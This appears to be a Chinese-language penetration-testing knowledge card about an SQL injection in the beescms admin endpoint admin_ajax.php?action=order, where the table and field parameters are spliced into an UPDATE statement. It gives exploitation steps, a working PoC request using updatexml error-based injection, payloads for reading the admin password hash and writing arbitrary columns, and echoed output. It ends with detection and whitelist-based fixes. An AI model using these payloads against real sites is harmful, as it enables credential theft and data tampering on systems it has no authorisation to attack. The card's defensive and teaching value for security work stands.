---
id: web-generic-sqli-beescms-admin-ajax-order-table-field-update-injection
title: beescms 后台 admin_ajax.php?action=order 把 table/field 直接拼进 UPDATE：动态表列名标识符注入 + 报错回显
type: scenario
domain: web
path: web/generic/sqli
technique: update-statement-table-column-identifier-injection
aliases:
- beescms order 注入
- table/field 注入
- update set 字段名注入
- admin_ajax.php SQL注入
- 动态表名 列名 注入
tags:
- sqli
- php
- mysql
- update
- identifier-injection
- error-based
- backend
- cms
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V794
  verified_at: '2026-11-15T01:54:00+08:00'
  notes: '已对照原文与图25-28核对：action=order 的 table/field 直接拼接 UPDATE 的标识符位置，table=1 报 Table ''beescms.bees_1''、table=admin&field=admin_mail=111 or updatexml(...) 回显 #beescms 与原文一致；未复跑，依赖后台会话与 UPDATE 权限。'
---

## 一句话结论

beescms 后台 `admin/admin_ajax.php?action=order` 把 `$_REQUEST['table']` 拼进 `UPDATE` 的表名位置、把 `$_REQUEST['field']` 拼进 `SET` 的列名位置，再在列名后追加 `=intval($value)`；由于表名/列名是 SQL 标识符而非字符串字面量，`addslashes` 之类对引号的转义完全无效，攻击者用 `field=admin_mail=111 or updatexml(...)-- ` 即可把 `=` 后的赋值改写成 `OR` 条件触发报错注入，借 `query()` 回显读库。

## 原理

- 代码形态：`$table=$_REQUEST['table']; $field=$_REQUEST['field']; $id=intval($_REQUEST['id']); $sql="update ".DB_PRE."{$table} set {$field}=".intval($value)." where id={$id}";`，随后执行并更新缓存。
- 可注入点有两个：`{$table}` 位于 `UPDATE <表>` 的标识符位置，`{$field}` 位于 `SET <列>=` 的标识符位置。SQL 标识符不能加引号参数化，只能靠白名单校验；代码对两者都没有校验，仅全局 `addsl()` 对请求值做了 `addslashes`，这对 `admin_mail=111 or updatexml(...)` 这种不含引号的语句没有任何约束作用。
- `field` 的值被原样放在 `set ` 之后：传入 `admin_mail=111 or updatexml(1,concat(0x23,database()),1)-- ` 时，最终 SQL 变成 `update bees_admin set admin_mail=111 or updatexml(1,concat(0x23,database()),1)-- =0 where id=0`；`-- ` 注释掉后面由 `intval($value)` 和 `where` 拼出的尾巴，`OR` 让 `updatexml` 在行匹配阶段被求值。
- `updatexml` 第二个参数传入 `concat(0x23,(select ...))` 产生非法 XPath，MySQL 在 `XPATH syntax error` 中回显查询结果；本 CMS 的 `query()` 会把 `mysql_error()` 和完整 SQL 打印到页面，错误回显即数据出口。
- `table` 也可单独注入：`table=1` 会得到 `update bees_1 ...`，说明表名位置同样未做白名单；它可用于探测表前缀，但主要数据外带仍走 `field` 的 `OR` 条件。
- 这个点的可复用价值在于「UPDATE 的 SET 子句字段名可控」：它既不是字符串上下文也不是数字上下文，常规的 `addslashes`/`intval`/引号包裹都防不住，必须在代码层做标识符白名单（`in_array($field, [...])`）。

## 触发条件

- 攻击者持有后台会话（或先通过登录注入/会话伪造获得），能访问 `/admin/admin_ajax.php`。
- `action=order` 分支可被调用，且 `table`/`field` 未做白名单/映射校验。
- 数据库账号对目标表有 `UPDATE` 权限；`updatexml` 可用（MySQL 5.1+）。
- 页面保留 `query()` 的报错回显（`err('操作数据库失败'.mysql_error()...)`）。

## 利用步骤

1. 登录后台后直接构造 order 请求，先用 `table=1&field=aaa=111` 观察报错中的表名是否为 `bees_1`，确认 table 参数可注入、取得库前缀。
2. 换真实表 `table=admin`，在 `field` 中写入赋值和 `OR` 条件：
   `field=admin_mail=111 or updatexml(1,concat(0x23,database()),1)-- `
   让 `updatexml` 的非法 XPath 回显库名。
3. 将 `database()` 换成 `user()`、`version()`，或 `(select admin_password from bees_admin limit 1)` 读取管理员哈希。
4. 由于 `-- ` 依赖空格，URL 中写成 `--%20` 或 `--+`；若 `-- ` 被过滤，可用 `#`（URL 编码 `%23`）替代注释。
5. 如果需要写文件，可将 `OR` 条件换成 `AND` 组合堆叠语句（若驱动支持多语句）或改用同一后台的其它注入点。

## PoC

```http
GET /admin/admin_ajax.php?action=order&table=admin&field=admin_mail=111%20or%20updatexml(1,concat(0x23,database()),1)--%20 HTTP/1.1
Host: target
Cookie: PHPSESSID=<admin session>
```

```text
# 页面回显（节选）
操作数据库失败XPATH syntax error: '#beescms'
sql:update bees_admin set admin_mail=111 or updatexml(1,concat(0x23,database()),1)-- =0 where id=0
```

```text
# 表名位置探测
GET /admin/admin_ajax.php?action=order&table=1&field=aaa=111 or updatexml(1,concat(0x23,database()),1)--+
# 报错：Table 'beescms.bees_1' doesn't exist
```

## 变体与关联

- 变体：`field` 中不用 `OR`，直接用 `,` 追加第二个赋值（如 `field=admin_mail=111,admin_name=0x...`）可写任意列；若 `value` 的 `intval` 包裹导致语法问题，用 `-- ` 截断。
- 变体：`table` 位置可尝试 `admin` 之外的表名排序，或结合 `information_schema` 报错在错误信息里回显表结构。
- 关联：[[web-generic-sqli-mysql-escape-function-numeric-context-bypass]] 是数字上下文的同类「转义无效」原理；本卡是针对 `UPDATE ... SET <列>=` 的标识符注入形态。
- 边界：`table`/`field` 经白名单映射（如 `$fields = ['sort','is_disable']`）后失效；`query()` 不再回显错误、或 WAF 拦截 `updatexml` 时降级为盲注/其它注入点。

## 检测与防御

- 检测：后台请求 `admin_ajax.php?action=order` 的 `table`/`field` 含有 `=`、空格、`or`、`updatexml`、`--`、`#` 等非标识符字符；SQL 错误页回显库名。
- 修复：`table`、`field` 必须走白名单映射，只允许预定义的表名/列名；不要直接把请求值拼进 `UPDATE/SELECT` 的标识符位置。
- 加固：`value` 用 `intval` 之外还应对 `field` 做正则 `^[a-zA-Z0-9_]+$` 校验；关闭数据库错误回显；对后台 AJAX 接口统一加 CSRF 与权限校验。
